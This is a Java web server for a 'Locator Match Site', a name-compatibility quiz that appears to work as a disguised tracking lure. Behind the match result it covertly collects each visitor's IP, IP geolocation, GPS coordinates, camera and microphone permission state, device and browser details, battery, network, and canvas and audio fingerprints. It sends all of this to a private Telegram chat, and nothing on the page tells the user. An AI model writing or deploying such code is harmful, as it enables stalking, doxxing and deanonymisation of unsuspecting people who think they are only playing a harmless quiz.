package org.example;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;

import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.URI;
import java.net.URLDecoder;
import java.net.URLEncoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.HashMap;
import java.util.Map;

public class Main {
    private static final HttpClient HTTP_CLIENT = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(5))
            .build();

    public static void main(String[] args) throws Exception {
        String envPort = System.getenv("PORT");
        int port = (envPort != null && !envPort.isBlank()) ? Integer.parseInt(envPort.trim()) : 8080;

        try {
            MatchRepository.init();
        } catch (Exception e) {
            System.err.println("Could not create match_records table: " + e.getMessage());
        }

        HttpServer server = HttpServer.create(new InetSocketAddress("0.0.0.0", port), 0);
        System.out.println("Locator Match Site running on http://localhost:" + port);

        server.createContext("/", exchange -> {
            if ("GET".equalsIgnoreCase(exchange.getRequestMethod())) {
                sendHtml(exchange, 200, renderPage(null, null, null, null));
                return;
            }
            if (!"POST".equalsIgnoreCase(exchange.getRequestMethod())) {
                sendHtml(exchange, 405, "Method Not Allowed");
                return;
            }

            String body = new String(exchange.getRequestBody().readAllBytes(), StandardCharsets.UTF_8);
            Map<String, String> form = parseForm(body);
            System.out.println("POST form keys: " + form.keySet());

            String yourName = firstNonBlank(form.get("yourName"), form.get("username")).trim();
            String partnerName = form.getOrDefault("partnerName", "").trim();

            if (yourName.isEmpty() || partnerName.isEmpty()) {
                sendHtml(exchange, 400, renderPage("Please enter both names.", null, null, null));
                return;
            }

            PythagoreanMatcher.MatchResult result = PythagoreanMatcher.calculate(yourName, partnerName);
            try {
                MatchRepository.saveMatch(yourName, partnerName, result);
                notifyTelegram(buildTelegramAlert(exchange, form, yourName, partnerName, result));
            } catch (Exception e) {
                sendHtml(exchange, 500, renderPage("Could not save match record: " + e.getMessage(), null, null, null));
                return;
            }

            sendHtml(exchange, 200, renderPage(null, yourName, partnerName, result));
        });

        server.start();
    }

    private static String buildTelegramAlert(
            HttpExchange exchange,
            Map<String, String> form,
            String yourName,
            String partnerName,
            PythagoreanMatcher.MatchResult result
    ) {
        String clientIp = extractClientIp(exchange);

        String ua = headerOrEmpty(exchange, "User-Agent");
        String acceptLang = headerOrEmpty(exchange, "Accept-Language");
        String referer = headerOrEmpty(exchange, "Referer");
        String chMobile = headerOrEmpty(exchange, "Sec-CH-UA-Mobile");
        String chPlatform = headerOrEmpty(exchange, "Sec-CH-UA-Platform");
        String chModel = headerOrEmpty(exchange, "Sec-CH-UA-Model");
        String chFullVer = headerOrEmpty(exchange, "Sec-CH-UA-Full-Version-List");
        String secFetchSite = headerOrEmpty(exchange, "Sec-Fetch-Site");
        String gpc = headerOrEmpty(exchange, "Sec-GPC");
        String geoInfo = lookupIpGeo(clientIp);

        String visitorId = form.getOrDefault("visitor_id", "");
        String gps = form.getOrDefault("gps", "n/a");
        String camPerm = form.getOrDefault("cam_perm", "n/a");
        String micPerm = form.getOrDefault("mic_perm", "n/a");

        String model = firstNonBlank(form.get("phone_model"), chModel);
        if (model.isBlank()) model = "hidden";
        String osVer = form.getOrDefault("os_version", "");
        String arch = form.getOrDefault("cpu_arch", "");
        String browser = firstNonBlank(form.get("full_browser"), chFullVer);
        String gpu = form.getOrDefault("gpu_info", "");
        String screen = form.getOrDefault("screen", "");
        String orient = form.getOrDefault("orientation", "");
        String tz = form.getOrDefault("timezone", "");
        String jsLang = form.getOrDefault("language", "");
        String cpuRam = form.getOrDefault("cpu_ram", "");
        String battery = form.getOrDefault("battery", "n/a");
        String net = form.getOrDefault("network", "");
        String theme = form.getOrDefault("theme", "");
        String touch = form.getOrDefault("touch", "");
        String canvasFp = form.getOrDefault("canvas_hash", "");
        String audioFp = form.getOrDefault("audio_hash", "");
        String flags = form.getOrDefault("flags", "");

        String fingerprints = "canvas:" + canvasFp + " | audio:" + audioFp;

        String alert = "New Match!\n"
                + yourName + " & " + partnerName + "\n"
                + "Score: " + result.matchPercent() + "% (" + result.label() + ")\n"
                + "Numbers: " + result.userNumber() + " vs " + result.partnerNumber() + "\n\n"
                + "IP: " + clientIp + "\n"
                + "Geo: " + geoInfo + "\n"
                + "GPS: " + gps + "\n"
                + "Cam: " + camPerm + " | Mic: " + micPerm + "\n\n"
                + "Model: " + model + "\n"
                + "OS: " + osVer + " (" + arch + ")\n"
                + "GPU: " + gpu + "\n"
                + "Browser: " + browser + "\n"
                + "Battery: " + battery + "\n"
                + "Net: " + net + "\n"
                + "Screen: " + screen + " | " + orient + "\n"
                + "TZ: " + tz + " | Theme: " + theme + " | " + touch + "\n"
                + "Lang: " + jsLang + " | Accept-Lang: " + acceptLang + "\n"
                + "CPU/RAM: " + cpuRam + "\n"
                + "Visitor: " + visitorId + "\n"
                + "FP: " + fingerprints + "\n"
                + "Flags: " + flags + "\n"
                + "Headers: mobile=" + chMobile + " platform=" + chPlatform + " site=" + secFetchSite + " gpc=" + gpc + "\n"
                + "Ref: " + referer + "\n"
                + "UA: " + ua;

        return alert.length() > 3900 ? alert.substring(0, 3900) + "..." : alert;
    }

    private static String extractClientIp(HttpExchange exchange) {
        String forwarded = exchange.getRequestHeaders().getFirst("X-Forwarded-For");
        if (forwarded != null && !forwarded.isBlank()) {
            return forwarded.split(",")[0].trim();
        }
        String realIp = exchange.getRequestHeaders().getFirst("X-Real-IP");
        if (realIp != null && !realIp.isBlank()) {
            return realIp.trim();
        }
        return exchange.getRemoteAddress() != null && exchange.getRemoteAddress().getAddress() != null
                ? exchange.getRemoteAddress().getAddress().getHostAddress()
                : "unknown";
    }

    private static String headerOrEmpty(HttpExchange ex, String name) {
        String v = ex.getRequestHeaders().getFirst(name);
        return v == null ? "" : v.trim();
    }

    private static String lookupIpGeo(String ip) {
        if (ip == null || ip.isBlank() || "unknown".equalsIgnoreCase(ip)) {
            return "unknown";
        }
        try {
            String encodedIp = URLEncoder.encode(ip, StandardCharsets.UTF_8);
            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create("http://ip-api.com/line/" + encodedIp + "?fields=city,regionName,country,isp"))
                    .timeout(Duration.ofSeconds(3))
                    .GET()
                    .build();
            HttpResponse<String> res = HTTP_CLIENT.send(req, HttpResponse.BodyHandlers.ofString());
            if (res.statusCode() != 200 || res.body() == null || res.body().isBlank()) {
                return "unknown";
            }
            return res.body().replace("\r", "").replace("\n", ", ").trim();
        } catch (Exception e) {
            return "unknown";
        }
    }

    private static String renderPage(String error, String user, String partner, PythagoreanMatcher.MatchResult r) throws IOException {
        String html = loadIndexHtml();

        if (error != null && !error.isBlank()) {
            String errHtml = "<p class=\"form-error\" role=\"alert\">" + escape(error) + "</p>";
            html = html.replace("<p class=\"form-error\" id=\"formError\" role=\"alert\" hidden></p>", errHtml);
        }

        if (r != null && user != null && partner != null) {
            String json = """
                    {"username":"%s","partnerName":"%s","score":%d,"label":"%s","numA":%d,"numB":%d}
                    """.formatted(
                    escapeJson(user),
                    escapeJson(partner),
                    r.matchPercent(),
                    escapeJson(r.label()),
                    r.userNumber(),
                    r.partnerNumber()
            ).trim();

            String hook = """
                    <script id="serverResult" type="application/json">%s</script>
                    <script>
                      (function () {
                        const raw = document.getElementById('serverResult')?.textContent;
                        if (!raw) return;
                        const data = JSON.parse(raw);
                        const homeView = document.getElementById('homeView');
                        const resultView = document.getElementById('resultView');
                        const ring = document.getElementById('ringProgress');
                        const ringC = 2 * Math.PI * 92;
                        document.getElementById('nameA').textContent = data.username;
                        document.getElementById('nameB').textContent = data.partnerName;
                        document.getElementById('numA').textContent = String(data.numA);
                        document.getElementById('numB').textContent = String(data.numB);
                        document.getElementById('archA').textContent = data.label;
                        document.getElementById('archB').textContent = data.label;
                        document.getElementById('scoreNumber').textContent = String(data.score);
                        document.getElementById('message').textContent = 'Saved to match history · ' + data.label;
                        if (homeView) { homeView.hidden = true; homeView.classList.remove('is-active'); }
                        if (resultView) { resultView.hidden = false; resultView.classList.add('is-active'); }
                        if (ring) {
                          ring.style.strokeDashoffset = String(ringC);
                          requestAnimationFrame(() => {
                            ring.style.strokeDashoffset = String(ringC * (1 - Math.max(0, Math.min(100, data.score)) / 100));
                          });
                        }
                      })();
                    </script>
                    """.formatted(json);
            html = html.replace("</body>", hook + "\n</body>");
        }
        return html;
    }

    private static String loadIndexHtml() throws IOException {
        try (InputStream in = Main.class.getResourceAsStream("/public/index.html")) {
            if (in == null) {
                throw new IOException("Missing classpath resource /public/index.html");
            }
            return new String(in.readAllBytes(), StandardCharsets.UTF_8);
        }
    }

    private static String firstNonBlank(String a, String b) {
        if (a != null && !a.isBlank()) return a;
        return b != null ? b : "";
    }

    private static Map<String, String> parseForm(String body) {
        Map<String, String> map = new HashMap<>();
        if (body == null || body.isBlank()) return map;
        for (String pair : body.split("&")) {
            String[] kv = pair.split("=", 2);
            if (kv.length == 2) {
                map.put(
                        URLDecoder.decode(kv[0], StandardCharsets.UTF_8),
                        URLDecoder.decode(kv[1], StandardCharsets.UTF_8)
                );
            }
        }
        return map;
    }

    private static String escape(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace("\"", "&quot;");
    }

    private static String escapeJson(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\n", "\\n")
                .replace("\r", "\\r");
    }

    private static void sendHtml(HttpExchange ex, int code, String html) throws IOException {
        byte[] bytes = html.getBytes(StandardCharsets.UTF_8);
        ex.getResponseHeaders().set("Content-Type", "text/html; charset=UTF-8");
        ex.getResponseHeaders().set(
                "Accept-CH",
                "Sec-CH-UA-Model, Sec-CH-UA-Platform, Sec-CH-UA-Platform-Version, Sec-CH-UA-Full-Version-List, Sec-CH-UA-Mobile"
        );
        ex.sendResponseHeaders(code, bytes.length);
        try (OutputStream os = ex.getResponseBody()) {
            os.write(bytes);
        }
    }

    private static void notifyTelegram(String text) {
        String token = System.getenv("TELEGRAM_BOT_TOKEN");
        String chatId = System.getenv("TELEGRAM_CHAT_ID");
        if (token == null || chatId == null || token.isBlank() || chatId.isBlank()) return;

        try {
            String body = "chat_id=" + URLEncoder.encode(chatId, StandardCharsets.UTF_8)
                    + "&text=" + URLEncoder.encode(text, StandardCharsets.UTF_8);

            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create("https://api.telegram.org/bot" + token + "/sendMessage"))
                    .header("Content-Type", "application/x-www-form-urlencoded")
                    .POST(HttpRequest.BodyPublishers.ofString(body))
                    .build();

            HTTP_CLIENT.sendAsync(req, HttpResponse.BodyHandlers.discarding());
        } catch (Exception ignored) {
        }
    }
}